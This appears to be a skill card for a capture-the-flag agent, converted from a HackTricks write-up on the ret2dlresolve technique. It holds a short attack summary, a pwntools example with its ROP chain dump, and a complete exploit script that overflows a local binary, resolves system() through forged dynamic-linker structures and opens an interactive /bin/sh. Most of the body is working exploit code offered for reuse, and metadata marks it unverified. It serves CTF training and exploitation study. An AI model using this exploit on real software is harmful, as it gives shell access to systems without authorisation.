---
id: challenge-ret2dlresolve-899500
name: Ret2dlresolve (5319fc)
description: 1. Write fake estructures in some place 2. Set the first argument of system ($rdi = &'/bin/sh') 3. Set on the stack the addresses to the structures to call _dl_runtime_resolve 4. Call _dl_runtime_resolve 5. system will be resolved and called with '/bin/sh' as argument From the pwntools documentation, this is how a ret2dlresolve attack look like:
category: pwn
triggers: [ret2dlresolve, buffer_overflow, unknown]
tools: [python, pwntools, gdb, checksec]
artifacts: [.elf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-936655ea518c
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2dlresolve

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-936655ea518c.json` (`TECH-1EAB44A92BF95704`)
**Source validation:** `imported`

## When to use

- Ret2dlresolve
- buffer_overflow
- Unknown

## Steps

### 1. Attack Summary

1. Write fake estructures in some place 2. Set the first argument of system ($rdi = &'/bin/sh') 3. Set on the stack the addresses to the structures to call _dl_runtime_resolve 4. Call _dl_runtime_resolve 5. system will be resolved and called with '/bin/sh' as argument From the pwntools documentation, this is how a ret2dlresolve attack look like:

```python
context.binary = elf = ELF(pwnlib.data.elf.ret2dlresolve.get('amd64'))
>>> rop = ROP(elf)
>>> dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["echo pwned"])
>>> rop.read(0, dlresolve.data_addr) # do not forget this step, but use whatever function you like
>>> rop.ret2dlresolve(dlresolve)
>>> raw_rop = rop.chain()
>>> print(rop.dump())
0x0000:         0x400593 pop rdi; ret
0x0008:              0x0 [arg0] rdi = 0
0x0010:         0x400591 pop rsi; pop r15; ret
0x0018:         0x601e00 [arg1] rsi = 6299136
0x0020:      b'iaaajaaa' 
0x0028:         0x4003f0 read
0x0030:         0x400593 pop rdi; ret
0x0038:         0x601e48 [arg0] rdi = 6299208
0x0040:         0x4003e0 [plt_init] system
0x0048:          0x15670 [dlresolve index]
```

### 2. Pure Pwntools

You can find an example of this technique here containing a very good explanation of the final ROP chain, but here is the final exploit used:

```python
from pwn import *

elf = context.binary = ELF('./vuln', checksec=False)
p = elf.process()
rop = ROP(elf)

# create the dlresolve object
dlresolve = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])

rop.raw('A' * 76)
rop.read(0, dlresolve.data_addr) # read to where we want to write the fake structures
rop.ret2dlresolve(dlresolve)     # call .plt and dl-resolve() with the correct, calculated reloc_offset

log.info(rop.dump())

p.sendline(rop.chain())
p.sendline(dlresolve.payload)    # now the read is called and we pass all the relevant structures in

p.interactive()
```

## Placeholders to review

`ROP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
